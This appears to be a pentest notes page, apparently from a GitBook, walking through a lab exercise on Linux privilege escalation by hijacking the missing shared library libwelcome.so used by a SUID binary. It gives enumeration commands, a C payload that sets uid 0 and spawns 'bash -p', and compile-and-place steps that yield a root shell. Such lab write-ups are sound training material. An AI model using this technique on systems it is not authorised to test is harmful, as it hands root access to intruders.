---
description: >-
  Shared Library Hijacking (libwelcome.so) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: link
---

# Shared Library Hijacking (libwelcome.so) - Linux Privilege Escalation

## What It Is

Shared library hijacking abuses the dynamic loader when a privileged binary loads a missing, writable, or attacker-controlled shared object. A malicious `.so` can execute code with the privileges of the loading process. This specific page focuses on **Shared Library Hijacking (libwelcome.so)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
ldd <binary>
strace -f <binary> 2>&1 | grep -i open
```

## Examples
<details>

<summary>Vulnerable machinery website <a href="https://attackdefense.com/challengedetails?cid=90"><strong>attackdefense</strong></a><strong>:</strong></summary>



</details>

Search for files with permissions [SUID](../suid):

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../.gitbook/assets/Pasted image 20231206224757.png" alt=""><figcaption></figcaption></figure>

If we had the **writing ability**, we could have indicated **the path to which libwelcome.so must go:

<figure><img src="../../.gitbook/assets/Pasted image 20231206225136.png" alt=""><figcaption></figcaption></figure>

By examining the ** configuration files**, we can see that the library is pointing to a path that does not exist (/home/student/lib):

<figure><img src="../../.gitbook/assets/Pasted image 20231206225437.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/Pasted image 20231206225516.png" alt=""><figcaption></figcaption></figure>

What we will do will be to **create a folder bearing the name of lib with the test.c** file:

<figure><img src="../../.gitbook/assets/Pasted image 20231206230137.png" alt=""><figcaption></figcaption></figure>

This test.c script ** will give us a Bash** terminal as root user:

```c
#include <stdio.h>
#include <unistd.h>

int welcome(){
        setuid(0);
        setgid(0);
        system("bash -p");
        return 0;
}
```

Once the script is created, let's finally create the **libwelcome.so** file:

```bash
gcc -fPIC -shared test.c -o libwelcome.so
```

<figure><img src="../../.gitbook/assets/Pasted image 20231206230751.png" alt=""><figcaption></figcaption></figure>

Once created, ** let's put it in the dir directory** and he interprets it perfectly:

```bash
ldd /usr/bin/welcome
mv libwelcome.so lib
```

<figure><img src="../../.gitbook/assets/Pasted image 20231206231008.png" alt=""><figcaption></figcaption></figure>

Let's run again **/usr/bin/welcome** and now he **sends us a Bash terminal as root**:

<figure><img src="../../.gitbook/assets/Pasted image 20231206231427.png" alt=""><figcaption></figcaption></figure>
